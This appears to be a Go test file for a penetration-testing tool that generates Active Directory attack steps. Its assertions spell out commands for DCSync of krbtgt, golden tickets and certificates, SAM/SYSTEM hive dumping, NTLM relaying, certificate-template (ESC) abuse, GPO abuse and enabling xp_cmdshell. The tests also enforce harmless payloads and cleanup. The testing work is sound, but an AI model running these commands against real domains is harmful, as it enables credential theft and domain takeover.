package ui

import "testing"

// intelHelpers builds the steps for an edge and reports lines that are missing or should not be there.
const intelHelpers = `
import { EDGE_INTEL, getEdgeIntel } from "./edge-intel.js";
import { checkStep, edgeChecks, splitSteps } from "./edge-check.js";
let bad = 0;
const fail = (m) => { bad++; console.log(m); };
const steps = (kind, srcKind, srcName, tgtKind, tgtName, more = {}) =>
  getEdgeIntel({ kind, srcKind, srcName, tgtKind, tgtName, domain: "corp.local", dcHost: "dc01.corp.local", ...more });
const lines = (text) => splitSteps(text).steps.flatMap((s) => s.cmd.split("\n"));
const has = (text, line, what) => { if (!lines(text).includes(line)) fail(what + " lacks: " + line + "\n" + text); };
const hasNot = (text, re, what) => { const l = lines(text).find((x) => re.test(x)); if (l) fail(what + " has " + re + ": " + l); };
`

// Without -command pyGPOAbuse adds a local administrator with a password that everybody knows, on
// every computer in scope. The examples only write a file.
func TestGPOTaskIsHarmless(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
const cases = [["GPLink", "GPO", "Baseline", "OU", "Servers"], ["GPOAppliesTo", "GPO", "Baseline", "User", "da@CORP.LOCAL"], ["WriteGPLink", "User", "svc web@CORP.LOCAL", "OU", "Servers"]];
for (const kind of ["GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "Owns"]) cases.push([kind, "User", "svc web@CORP.LOCAL", "GPO", "Baseline"]);
for (const c of cases) {
  const r = steps(...c);
  for (const l of lines(r.linuxSteps).filter((x) => /^pygpoabuse/.test(x) && !/ --cleanup$/.test(x))) {
    if (!l.endsWith(" -command 'whoami > C:\\Windows\\Temp\\kad-check.txt'")) fail(c[0] + ": pyGPOAbuse runs its default command: " + l);
  }
  const win = lines(r.windowsSteps).filter((x) => /^SharpGPOAbuse/.test(x));
  if (!win.length) fail(c[0] + ": no SharpGPOAbuse step");
  for (const l of win) if (!l.includes(' --Arguments "/c whoami > C:\\Windows\\Temp\\kad-check.txt" ')) fail(c[0] + ": SharpGPOAbuse changes the computer: " + l);
  hasNot(r.windowsSteps, /localgroup/, c[0]);
}
process.exit(bad ? 1 : 0);
`)
}

// A coerced computer's ticket is encrypted with its AES key, which krbrelayx only has when it is given.
func TestRelayListenersGetWhatTheyNeed(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
has(steps("CoerceToTGT", "Computer", "WEB01.CORP.LOCAL", "Domain", "CORP.LOCAL").linuxSteps, "krbrelayx.py -aesKey <aes256_key>", "a computer source");
has(steps("CoerceToTGT", "User", "svc@CORP.LOCAL", "Domain", "CORP.LOCAL").linuxSteps, "krbrelayx.py -hashes 'aad3b435b51404eeaad3b435b51404ee:<nt_hash>'", "a user source");
has(steps("UnconstrainedDelegation", "User", "bob@CORP.LOCAL", "Computer", "WEB01.CORP.LOCAL").linuxSteps, "krbrelayx.py -aesKey <aes256_key>", "UnconstrainedDelegation");
for (const kind of Object.keys(EDGE_INTEL)) {
  const r = steps(kind, "User", "bob@CORP.LOCAL", "EnterpriseCA", "corp-CA");
  for (const l of lines(r.linuxSteps)) if (/^impacket-ntlmrelayx/.test(l) && !/ -smb2support( |$)/.test(l)) fail(kind + ": the relay listener has no SMB2: " + l);
}
const web = steps("CoerceAndRelayNTLMToLDAP", "Group", "Authenticated Users", "Computer", "WS01.CORP.LOCAL").windowsSteps;
if (!web.includes("sc.exe \\\\<host> query webclient")) fail("sc.exe needs a server name with two backslashes: " + web);
process.exit(bad ? 1 : 0);
`)
}

// A trust edge starts in the partner domain, so its krbtgt key and its accounts are what the steps use.
func TestTrustStepsUseThePartnerDomain(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
for (const kind of ["SpoofSIDHistory", "CrossForestTrust"]) {
  const r = steps(kind, "Domain", "PARTNER.LOCAL", "Domain", "CORP.LOCAL");
  const tool = lines(r.linuxSteps);
  if (!tool.some((l) => l.startsWith("impacket-ticketer -domain partner.local -domain-sid <src_domain_sid> "))) fail(kind + ": the ticket is not forged in the partner domain: " + r.linuxSteps);
  if (!tool.some((l) => l.endsWith(" 'partner.local/<user>@<target_host_fqdn>'"))) fail(kind + ": the ticket is used as an account of the wrong domain: " + r.linuxSteps);
  if (/<trust_or_krbtgt>/.test(r.windowsSteps) || !/ \/krbtgt:<src_krbtgt> /.test(r.windowsSteps)) fail(kind + ": /krbtgt takes the krbtgt key only: " + r.windowsSteps);
  if (!/ \/dc:<src_dc_fqdn> /.test(r.windowsSteps)) fail(kind + ": Rubeus golden needs the DC's FQDN: " + r.windowsSteps);
}
has(steps("SameForestTrust", "Domain", "CHILD.CORP.LOCAL", "Domain", "CORP.LOCAL").linuxSteps, "raiseChild.py 'child.corp.local/Administrator:<pass>'", "SameForestTrust");
process.exit(bad ? 1 : 0);
`)
}

func TestCertificateStepsFitTogether(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
const pki = ",CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local";
for (const [name, dn] of [["NTAuthCertificates", "CN=NTAuthCertificates" + pki], ["corp-CA", "CN=corp-CA,CN=Certification Authorities" + pki]]) {
  // The next step takes base64, which bloodyAD prints with --raw only.
  const r = steps("GenericAll", "User", "bob@CORP.LOCAL", "Container", name, { tgtDN: dn });
  has(r.linuxSteps, "bloodyAD -d corp.local -u 'bob' -p '<pass>' --host dc01.corp.local get object '" + dn + "' --attr cACertificate --raw", name);
}
// CA names often have spaces.
for (const kind of Object.keys(EDGE_INTEL)) for (const tgtKind of ["CertTemplate", "Group", "EnterpriseCA"]) {
  hasNot(steps(kind, "CertTemplate", "Web", tgtKind, "TGT").linuxSteps, / -ca <ca_name>/, kind + " on " + tgtKind);
}
// ForgeCert always sets a password on the PFX, so the login needs it.
const golden = lines(steps("GoldenCert", "Computer", "CA01.CORP.LOCAL", "Domain", "CORP.LOCAL").windowsSteps);
const forge = golden.findIndex((l) => /^ForgeCert\.exe .* --NewCertPath admin\.pfx --NewCertPassword <pfx_password>$/.test(l));
if (forge < 0 || !/^Rubeus\.exe asktgt \/user:administrator .*\/certificate:admin\.pfx \/password:<pfx_password> /.test(golden[forge + 1] || "")) fail("the PFX of ForgeCert is not used with its password: " + golden.join("\n"));
process.exit(bad ? 1 : 0);
`)
}

// These built-in groups have a space in their name, which must not hide their steps.
func TestBuiltInGroupSteps(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
const backup = steps("MemberOf", "User", "bob@CORP.LOCAL", "Group", "BACKUP OPERATORS@CORP.LOCAL");
has(backup.linuxSteps, "nxc smb dc01.corp.local -u 'bob' -p '<pass>' -M backup_operator", "Backup Operators");
for (const l of ["reg save HKLM\\SAM C:\\Temp\\sam.hiv", "reg save HKLM\\SYSTEM C:\\Temp\\sys.hiv", "reg save HKLM\\SECURITY C:\\Temp\\sec.hiv"]) has(backup.windowsSteps, l, "Backup Operators");
hasNot(backup.windowsSteps, /&/, "Backup Operators");
const remote = steps("MemberOf", "User", "bob@CORP.LOCAL", "Group", "Remote Management Users@CORP.LOCAL");
has(remote.linuxSteps, "evil-winrm -i dc01.corp.local -u 'bob' -p '<pass>'", "Remote Management Users");
has(remote.windowsSteps, "Enter-PSSession -ComputerName <dc_hostname>", "Remote Management Users");
if (!/no exploitation command required/.test(steps("MemberOf", "User", "bob@CORP.LOCAL", "Group", "IT STAFF@CORP.LOCAL").linuxSteps)) fail("an ordinary group has steps");
process.exit(bad ? 1 : 0);
`)
}

func TestStepsFitTheObject(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
// The attribute lines follow the DN that grep finds.
has(steps("WriteProperty", "User", "bob@CORP.LOCAL", "User", "alice@CORP.LOCAL").linuxSteps,
  "bloodyAD -d corp.local -u 'bob' -p '<pass>' --host dc01.corp.local get writable --detail | grep -i -A 20 'alice'", "WriteProperty");
// A dMSA that is already linked needs its ticket, not another dMSA.
const linked = steps("BadSuccessor", "GMSA", "dmsa1$@CORP.LOCAL", "User", "Administrator@CORP.LOCAL");
hasNot(linked.linuxSteps, /-action add/, "a linked dMSA");
hasNot(linked.windowsSteps, /New-ADServiceAccount|Set-ADServiceAccount/, "a linked dMSA");
has(linked.windowsSteps, "Rubeus.exe asktgs /targetuser:dmsa1$ /service:krbtgt/corp.local /dmsa /opsec /ptt /nowrap /ticket:<tgt_of_a_password_reader>", "a linked dMSA");
for (const [k, n] of [["User", "bob"], ["GMSA", "svc$"]]) {
  has(steps("BadSuccessor", k, n + "@CORP.LOCAL", "Domain", "CORP.LOCAL").windowsSteps, "New-ADServiceAccount -Name kad_dmsa -DNSHostName kad_dmsa.corp.local -CreateDelegatedServiceAccount -Path '<OU DN>'", k + " that can create a dMSA");
}
const grant = steps("SelfGrantDelegation", "Computer", "WS01.CORP.LOCAL", "Domain", "CORP.LOCAL");
if (!/SeEnableDelegationPrivilege/.test(grant.linuxSteps) || !/SeEnableDelegationPrivilege/.test(grant.windowsSteps)) fail("SelfGrantDelegation does not name the privilege it needs");
// Get-GPInheritance takes a domain or an OU, not a site.
const site = { kind: "GPLink", srcName: "Baseline", srcKind: "GPO", domain: "corp.local", dcHost: "dc01.corp.local" };
const tools = (o) => edgeChecks({ ...site, ...o }).map((c) => c.tool).join();
if (tools({ tgtName: "Site HQ", tgtKind: "Container", tgtDN: "CN=HQ,CN=Sites,CN=Configuration,DC=corp,DC=local" }) !== "bloodyAD") fail("GPLink on a site offers a check that cannot work");
if (tools({ tgtName: "Servers", tgtKind: "OU", tgtDN: "OU=Servers,DC=corp,DC=local" }) !== "bloodyAD,PowerShell") fail("GPLink on an OU lost a check");
process.exit(bad ? 1 : 0);
`)
}

// A cleanup step has to put back what was there before, so the steps read the old value first and
// never wipe entries that somebody else made.
func TestCleanupRestoresTheOldState(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
// before checks that a line that reads or restores a value is there, and comes before or after another.
const order = (what, text, ...res) => {
  const all = lines(text);
  let at = -1;
  for (const re of res) {
    const i = all.findIndex((l, n) => n > at && re.test(l));
    if (i < 0) { fail(what + " lacks " + re + " in this order: " + all.join("\n")); return; }
    at = i;
  }
};
const pki = ",CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local";
const bob = ["User", "bob@CORP.LOCAL"];
const ws = ["Computer", "WS01.CORP.LOCAL"];

order("RBCD on Windows", steps("GenericAll", ...bob, ...ws).windowsSteps, /^Get-ADComputer 'WS01' -Properties PrincipalsAllowedToDelegateToAccount$/,
  /^Set-ADComputer 'WS01' -PrincipalsAllowedToDelegateToAccount \(Get-ADComputer/, /^Set-ADComputer 'WS01' -PrincipalsAllowedToDelegateToAccount '<old_account>'$/, /^Set-ADComputer 'WS01' -Clear /);

const read = /^Get-DomainObject -Identity 'IT' -SecurityMasks Owner$/, take = /^Set-DomainObjectOwner -Identity 'IT' -OwnerIdentity 'bob'$/, give = /^Set-DomainObjectOwner -Identity 'IT' -OwnerIdentity '<original_owner>'$/;
for (const kind of ["WriteOwner", "WriteOwnerLimitedRights"]) {
  const r = steps(kind, ...bob, "Group", "IT@CORP.LOCAL");
  order(kind + " on Windows", r.windowsSteps, read, take, give);
  order(kind + " on Linux", r.linuxSteps, / set owner 'IT' 'bob'$/, / set owner 'IT' '<original_owner>'$/);
}

for (const kind of ["ESC9", "ESC10", "ESC16"]) {
  const r = steps(kind, ...bob, "EnterpriseCA", "corp-CA");
  order(kind + " on Linux", r.linuxSteps, /^certipy account read .* -user '<victim>'$/, /-user '<victim>' -upn Administrator$/, /^certipy req /, /-user '<victim>' -upn '<old_upn>'$/, /^certipy auth /);
  order(kind + " on Windows", r.windowsSteps, /^Get-DomainObject -Identity '<victim>' -Properties userprincipalname$/, /userprincipalname='Administrator'/, /^Certify\.exe request /, /userprincipalname='<old_upn>'/, /^Rubeus\.exe asktgt \/user:Administrator /);
}

order("ESC7 on Windows", steps("ESC7", ...bob, "EnterpriseCA", "corp-CA").windowsSteps, / --esc6$/, / --officer /, / --template SubCA$/, / --esc6$/);

for (const kind of ["CoerceAndRelayNTLMToLDAP", "CoerceAndRelayNTLMToLDAPS"]) {
  const r = steps(kind, "Group", "Authenticated Users", ...ws).linuxSteps;
  order(kind, r, /--delegate-access$/, / -u '<admin>' .* remove rbcd 'WS01\$' '<new_computer\$>'$/, / -u '<admin>' .* remove object 'CN=<new_computer>,CN=Computers,DC=corp,DC=local'$/);
  order(kind, r, /--shadow-credentials /, /^pywhisker\.py .* -u '<admin>' .*--target 'WS01\$' --action list$/, /^pywhisker\.py .* -u '<admin>' .*--target 'WS01\$' --action remove --device-id <device_id>$/);
}

for (const [name, tgtKind, dn, change, undo] of [
  ["NTAuthCertificates", "Container", "CN=NTAuthCertificates" + pki, / cACertificate --raw --b64 .*<your_ca_certificate_b64>/, / cACertificate --raw --b64 -v '<certificate_there_now_b64>'$/],
  ["Root", "Container", "CN=Root,CN=Certification Authorities" + pki, / cACertificate --raw --b64 .*<your_ca_certificate_b64>/, / cACertificate --raw --b64 -v '<certificate_there_now_b64>'$/],
  ["corp-CA", "EnterpriseCA", "CN=corp-CA,CN=Enrollment Services" + pki, / certificateTemplates .*'<template>'$/, / certificateTemplates -v '<template_there_now>'$/],
  ["1.2.3", "Container", "CN=1.2.3,CN=OID" + pki, / msDS-OIDToGroupLink -v /, / msDS-OIDToGroupLink$/]
]) {
  order(name + " on Linux", steps("GenericAll", ...bob, tgtKind, name, { tgtDN: dn }).linuxSteps, / get object /, change, undo);
}
for (const name of ["NTAuthCertificates", "Root,CN=Certification Authorities"]) {
  const dn = "CN=" + name + pki;
  order(name + " on Windows", steps("GenericAll", ...bob, "Container", "x", { tgtDN: dn }).windowsSteps, /^certutil -dspublish /, /^certutil -viewdelstore "ldap:\/\/\/CN=.*\?cACertificate\?base\?objectClass=certificationAuthority"$/);
}
const oid = steps("GenericAll", ...bob, "Container", "1.2.3", { tgtDN: "CN=1.2.3,CN=OID" + pki }).windowsSteps;
order("issuance policy on Windows", oid, /^Get-ADObject .* -Properties msDS-OIDToGroupLink$/, / -Replace /, / -Clear msDS-OIDToGroupLink$/);
if (!/old value/.test(oid)) fail("issuance policy on Windows: a link that was there is wiped");

const sql = steps("SQLAdmin", ...bob, "Computer", "SQL01.CORP.LOCAL");
order("SQLAdmin on Linux", sql.linuxSteps, /sys\.configurations/, / enable_xp_cmdshell$/, / disable_xp_cmdshell$/);
order("SQLAdmin on Windows", sql.windowsSteps, /sys\.configurations/, /'xp_cmdshell', 1/, /'xp_cmdshell', 0; RECONFIGURE; EXEC sp_configure 'show advanced options', 0/);

const dmsa = steps("BadSuccessor", ...bob, "Domain", "CORP.LOCAL");
// badsuccessor.py puts the $ behind the name itself
order("BadSuccessor on Linux", dmsa.linuxSteps, / -action add -dmsa-name kad_dmsa .*-target-ou '<OU DN>'/, / -action delete -dmsa-name kad_dmsa -target-ou '<OU DN>'/);
order("BadSuccessor on Windows", dmsa.windowsSteps, /^New-ADServiceAccount -Name kad_dmsa .*-Path '<OU DN>'$/, /^Rubeus/, /^Remove-ADObject -Identity 'CN=kad_dmsa,<OU DN>'/);

const self = steps("SelfGrantDelegation", "Computer", "WS01.CORP.LOCAL", "Computer", "DC01.CORP.LOCAL");
order("SelfGrantDelegation on Linux", self.linuxSteps, / get object 'WS01\$' --attr msDS-AllowedToDelegateTo$/, / set object 'WS01\$' msDS-AllowedToDelegateTo -v /, /^impacket-getST /, / set object 'WS01\$' msDS-AllowedToDelegateTo$/);
order("SelfGrantDelegation on Windows", self.windowsSteps, /^Get-ADComputer /, / -Add @\{'msDS-AllowedToDelegateTo'/, / -Remove @\{'msDS-AllowedToDelegateTo'/, / '<old_account>'$/, / -Clear msDS-AllowedToActOnBehalfOfOtherIdentity$/);

order("OwnsLimitedRights on Linux", steps("OwnsLimitedRights", ...bob, "Group", "IT@CORP.LOCAL").linuxSteps, / add genericAll 'IT' 'bob'$/, / -action write /, / remove genericAll 'IT' 'bob'$/, / -action remove /);
const limited = steps("WriteOwnerLimitedRights", ...bob, "Group", "IT@CORP.LOCAL");
order("WriteOwnerLimitedRights on Linux", limited.linuxSteps, / remove genericAll 'IT' 'bob'$/, / set owner 'IT' '<original_owner>'$/);
order("WriteOwnerLimitedRights on Windows", limited.windowsSteps, /^Remove-DomainObjectAcl -TargetIdentity 'IT' /, give);

const officer = steps("ESC7", ...bob, "EnterpriseCA", "corp-CA").linuxSteps;
order("ESC7 on Linux", officer, / -list-templates$/, / -enable-template SubCA$/, / -disable-template SubCA$/, / -remove-officer 'bob'$/);
if (!/only if it was not in the list before\ncertipy ca .* -disable-template/.test(officer)) fail("ESC7 on Linux: SubCA is taken off a CA that offered it before");

const link = steps("WriteGPLink", ...bob, "OU", "Servers", { tgtDN: "OU=Servers,DC=corp,DC=local" }).windowsSteps;
order("GPO link on Windows", link, /^SharpGPOAbuse/, /^New-GPLink/, /^Remove-GPLink/, /^gpmc\.msc$/);
process.exit(bad ? 1 : 0);
`)
}

// In a scan of several domains the account signs in to its own domain, and the steps read and change
// the target in the target's.
func TestStepsUseEachObjectsOwnDomain(t *testing.T) {
	runEdgeJS(t, intelHelpers+`
const across = { domain: "eu.corp.local", tgtDomain: "corp.local", dcHost: "DC01.CORP.LOCAL", srcDcHost: "EU-DC01.EU.CORP.LOCAL", srcID: "S-1-5-21-1-2-3-1105" };
const eu = (kind, tgtKind, tgtName, srcKind = "User", srcName = "bob@EU.CORP.LOCAL", more = {}) => steps(kind, srcKind, srcName, tgtKind, tgtName, { ...across, ...more });
const user = eu("GenericAll", "User", "alice@CORP.LOCAL");
has(user.linuxSteps, "bloodyAD -d eu.corp.local -u 'bob' -p '<pass>' --host dc01.corp.local set password 'alice' '<new_pass>'", "reset");
has(user.linuxSteps, "impacket-changepasswd 'corp.local/alice@dc01.corp.local' -reset -altuser 'eu.corp.local/bob' -altpass '<pass>' -newpass '<new_pass>'", "reset with Impacket");
has(user.linuxSteps, "gettgtpkinit.py -cert-pfx shadow.pfx -pfx-pass '<pfx_password>' -dc-ip <dc_ip> 'corp.local/alice' shadow.ccache", "log in as the target");
has(user.windowsSteps, "Whisker.exe add /target:alice /domain:corp.local /dc:dc01.corp.local", "Whisker");
if (!user.notes.some((n) => n.includes("S-1-5-21-1-2-3-1105"))) fail("no note on the account's SID: " + user.notes);
const box = eu("GenericAll", "Computer", "WS01.CORP.LOCAL");
has(box.linuxSteps, "nxc smb WS01.CORP.LOCAL -d eu.corp.local -u 'bob' -p '<pass>' --laps", "LAPS");
has(box.linuxSteps, "bloodyAD -d eu.corp.local -u 'bob' -p '<pass>' --host eu-dc01.eu.corp.local remove object 'CN=<evilpc>,CN=Computers,DC=eu,DC=corp,DC=local'", "the computer account made in the source's domain");
const root = eu("DCSync", "Domain", "CORP.LOCAL");
has(root.linuxSteps, "impacket-secretsdump 'eu.corp.local/bob:<pass>'@dc01.corp.local -just-dc-ntlm", "DCSync");
has(root.windowsSteps, "lsadump::dcsync /domain:corp.local /user:krbtgt", "DCSync");
has(eu("WriteDacl", "Domain", "CORP.LOCAL").windowsSteps, "lsadump::dcsync /domain:corp.local /user:krbtgt", "WriteDacl");
if (!eu("GenericAll", "Domain", "CORP.LOCAL").linuxSteps.includes("-target-dn 'DC=corp,DC=local'")) fail("the domain's DN is not the target's");
const esc1 = eu("ESC4", "EnterpriseCA", "CORP-CA", "User", "bob@EU.CORP.LOCAL", { proof: "ESC4: BOB can modify template Web, published on an NTAuth CA, and reconfigure it into ESC1" });
has(esc1.linuxSteps, "certipy req -u 'bob@eu.corp.local' -p '<pass>' -dc-ip <dc_ip> -ca 'CORP-CA' -template 'Web' -upn 'administrator@corp.local' -sid '<administrator_sid>'", "ESC4");
has(eu("CanPSRemote", "Computer", "WS01.CORP.LOCAL").linuxSteps, "evil-winrm -i WS01.CORP.LOCAL -u 'eu.corp.local\\bob' -p '<pass>'", "WinRM");
// The checks read whichever of the two they are about.
const check = (kind, tgtKind, tgtName) => edgeChecks({ kind, srcName: "bob@EU.CORP.LOCAL", srcKind: "User", tgtName, tgtKind, ...across }).map((c) => c.cmd).join("\n");
for (const [kind, tgtKind, tgtName, want, never] of [
  ["GenericAll", "User", "alice@CORP.LOCAL", /--host 'dc01\.corp\.local'/, /eu-dc01/], ["DCSync", "Domain", "CORP.LOCAL", /-target-dn 'DC=corp,DC=local'/, /eu-dc01|DC=eu/],
  ["MemberOf", "Group", "IT@CORP.LOCAL", /-d 'eu\.corp\.local' --host 'eu-dc01\.eu\.corp\.local'/, /'dc01\.corp/], ["AllowedToDelegate", "Computer", "WS01.CORP.LOCAL", /-dc-host 'eu-dc01\.eu\.corp\.local' 'eu\.corp\.local\//, /'dc01\.corp/]
]) {
  const c = check(kind, tgtKind, tgtName);
  if (!want.test(c) || never.test(c)) fail("checks for " + kind + ": " + c);
}
// One domain: as before, and with no known DC a placeholder that says so.
for (const kind of Object.keys(EDGE_INTEL)) for (const tgtKind of ["User", "Computer", "Domain", "GPO", "EnterpriseCA"]) {
  const one = steps(kind, "User", "bob@CORP.LOCAL", tgtKind, "TGT@CORP.LOCAL"), two = steps(kind, "User", "bob@CORP.LOCAL", tgtKind, "TGT@CORP.LOCAL", { tgtDomain: "CORP.LOCAL", srcDcHost: "DC01.CORP.LOCAL" });
  if (JSON.stringify(one) !== JSON.stringify(two)) fail(kind + " on " + tgtKind + " differs when both ends name the same domain");
  hasNot(steps(kind, "User", "bob@CORP.LOCAL", tgtKind, "TGT@CORP.LOCAL", { dcHost: "" }).linuxSteps, /(--host|-dc-host|:\/\/|@)<dc_ip>/, kind + " on " + tgtKind);
}
process.exit(bad ? 1 : 0);
`)
}
